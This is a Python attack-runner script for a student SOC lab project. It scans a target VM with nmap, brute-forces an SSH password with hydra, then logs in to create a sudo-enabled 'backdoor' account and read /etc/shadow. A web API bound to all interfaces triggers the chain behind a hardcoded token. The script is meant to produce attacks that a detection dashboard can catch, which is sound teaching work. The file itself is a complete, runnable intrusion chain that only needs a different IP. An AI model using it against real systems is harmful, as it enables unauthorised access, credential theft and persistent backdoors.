#!/usr/bin/env python3
# Drishti SOC - Attack Lab runner ("Red Button")
# Owner: Gaurav (Attack Lead)
#
# Runs on the KALI VM. The dashboard's Red Button asks this program to start
# a controlled attack against OUR OWN Ubuntu lab VM:
#   1. port scan (nmap)  ->  2. SSH password guessing (hydra)  ->
#   3. log in and create a backdoor admin user + read /etc/shadow (paramiko)
#
# SAFETY: it only attacks the IP in TARGET. Never change TARGET to anything
#         outside our own lab network.
#
#   python3 attack_runner.py --target UBUNTU-VM-IP
import argparse
import re
import subprocess
import threading
import time
from datetime import datetime

import paramiko
import uvicorn
from fastapi import FastAPI, Header, HTTPException

TOKEN = "redbutton-2027"           # <-- must match RUNNER_TOKEN in config.py
TARGET = "192.168.43.21"           # <-- CHANGE to the Ubuntu lab VM's IP (our own VM only!)
TARGET_USER = "demo"               # the weak demo account on the Ubuntu VM
WORDLIST = "wordlist.txt"          # small password list; the real demo password is near the end

app = FastAPI(title="Drishti Attack Runner")
state = {"running": False, "log": []}


def log(msg):
    line = f"{datetime.now().strftime('%H:%M:%S')}  {msg}"
    print(line)
    state["log"].append(line)


def port_scan():
    log(f"[1/3] Port scan on {TARGET} (nmap top 200 ports)")
    out = subprocess.run(["nmap", "-Pn", "-T4", "--top-ports", "200", TARGET],
                         capture_output=True, text=True, timeout=300).stdout
    open_ports = re.findall(r"^(\d+)/tcp\s+open", out, re.M)
    log(f"      open ports found: {', '.join(open_ports) or 'none'}")


def brute_force():
    log(f"[2/3] SSH password guessing for user '{TARGET_USER}' (hydra)")
    out = subprocess.run(["hydra", "-l", TARGET_USER, "-P", WORDLIST, "-t", "4", "-f", "-I", f"ssh://{TARGET}"],
                         capture_output=True, text=True, timeout=600).stdout
    m = re.search(r"login:\s*(\S+)\s+password:\s*(\S+)", out)
    if m:
        log(f"      PASSWORD FOUND: {m.group(1)} / {m.group(2)}")
        return m.group(2)
    log("      password not found (is the demo password in wordlist.txt?)")
    return None


def post_exploit(password):
    log("[3/3] Logging in over SSH and acting like an attacker")
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(TARGET, username=TARGET_USER, password=password, timeout=15)
    commands = [
        "whoami",
        f"echo '{password}' | sudo -S -p '' useradd -m backdoor",
        f"echo '{password}' | sudo -S -p '' usermod -aG sudo backdoor",
        f"echo '{password}' | sudo -S -p '' cat /etc/shadow > /dev/null",
    ]
    for cmd in commands:
        shown = cmd.replace(password, "****")
        _, stdout, stderr = ssh.exec_command(cmd)
        stdout.channel.recv_exit_status()
        log(f"      ran: {shown}")
        time.sleep(1)
    ssh.close()


def full_chain():
    try:
        port_scan()
        time.sleep(3)
        password = brute_force()
        if password:
            time.sleep(2)
            post_exploit(password)
        log("Attack chain finished. Check the Drishti SOC dashboard!")
    except Exception as e:
        log(f"ERROR: {e}")
    finally:
        state["running"] = False


SCENARIOS = {"full_chain": full_chain,
             "portscan": lambda: (port_scan(), state.update(running=False)),
             "bruteforce": lambda: (brute_force(), state.update(running=False))}


@app.post("/run/{scenario}")
def run(scenario: str, x_token: str = Header(default="")):
    if x_token != TOKEN:
        raise HTTPException(401, "wrong token")
    if scenario not in SCENARIOS:
        raise HTTPException(404, f"unknown scenario, use one of {list(SCENARIOS)}")
    if state["running"]:
        return {"started": False, "message": "an attack is already running"}
    state.update(running=True, log=[])
    threading.Thread(target=SCENARIOS[scenario], daemon=True).start()
    return {"started": True, "scenario": scenario, "target": TARGET}


@app.get("/status")
def status():
    return state


@app.post("/cleanup")
def cleanup(password: str, x_token: str = Header(default="")):
    """Remove the backdoor user after the demo."""
    if x_token != TOKEN:
        raise HTTPException(401, "wrong token")
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(TARGET, username=TARGET_USER, password=password, timeout=15)
    _, stdout, _ = ssh.exec_command(f"echo '{password}' | sudo -S -p '' userdel -r backdoor")
    code = stdout.channel.recv_exit_status()
    ssh.close()
    return {"backdoor_removed": code == 0}


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="Drishti SOC attack runner (lab use only)")
    ap.add_argument("--target", default=TARGET, help="IP of OUR Ubuntu lab VM")
    ap.add_argument("--token", default=TOKEN, help="same as RUNNER_TOKEN in config.py")
    args = ap.parse_args()
    TARGET, TOKEN = args.target, args.token
    print(f"Attack runner ready. Target = {TARGET}  (our own lab VM only!)")
    uvicorn.run(app, host="0.0.0.0", port=9000)
